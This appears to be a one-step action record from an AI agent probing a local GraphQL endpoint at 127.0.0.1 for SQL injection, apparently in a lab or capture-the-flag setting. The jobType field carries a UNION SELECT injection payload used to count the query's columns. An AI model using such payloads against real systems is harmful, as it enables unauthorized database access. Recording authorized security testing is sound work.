# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行 UNION 列数探测，从4列开始

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 200 with data array containing values confirms 4 columns is correct; if column mismatch error, need more columns","directly_call_identifier":"union_col4_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1,2,3,4-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"},"human_readable_thought":"执行 UNION 列数探测，从4列开始"}
```

